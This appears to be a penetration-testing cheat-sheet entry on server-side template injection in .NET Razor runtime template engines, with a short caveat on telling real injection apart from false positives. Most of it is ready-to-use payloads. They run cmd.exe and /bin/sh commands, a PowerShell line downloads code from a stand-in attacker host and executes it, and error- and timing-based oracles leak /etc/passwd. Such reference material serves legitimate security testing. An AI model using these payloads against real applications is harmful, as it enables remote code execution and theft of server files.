# SSTI — .NET (Razor)

**Mechanism** — Razor compiles `@`-prefixed expressions and `@{ }` blocks to C# and runs them. SSTI
arises when user input reaches a **runtime template compile** — the `RazorEngine`/`RazorLight`
libraries (`Engine.Razor.RunCompile`, `Razor.Parse`), or an app that builds a `.cshtml`/template string
from user input and renders it. Because it's real C#, the whole BCL is reachable and RCE is direct.
```
@(7*7)                                                       # 49 → evaluation
@{ System.Diagnostics.Process.Start("cmd.exe","/c whoami"); }
@System.Diagnostics.Process.Start("powershell","-c \"iwr http://ATTACKER/x | iex\"")
# capture output:
@{
  var p = new System.Diagnostics.Process();
  p.StartInfo.FileName = "/bin/sh"; p.StartInfo.Arguments = "-c id";
  p.StartInfo.RedirectStandardOutput = true; p.StartInfo.UseShellExecute = false; p.Start();
}@p.StandardOutput.ReadToEnd()
```

**Caveat (avoid false positives)** — standard ASP.NET MVC/Razor **views** are compiled by the framework
from *trusted* `.cshtml` files; user input into a view *model* is **not** SSTI. SSTI needs user input
reaching a *template-compilation* API. RazorEngine shipped an `IsolatedRazorEngineService` sandbox
(separate AppDomain) that is frequently disabled or misused — if `@` shows up HTML-encoded in the
response, the app is likely treating your input as *data*, not template; confirm it actually reaches a
compile call before concluding SSTI.

**Blind oracle** — `@{ throw new System.Exception(System.IO.File.ReadAllText("/etc/passwd")); }`
error-exfil, or `@{ System.Threading.Thread.Sleep(5000); }` for a timing signal.
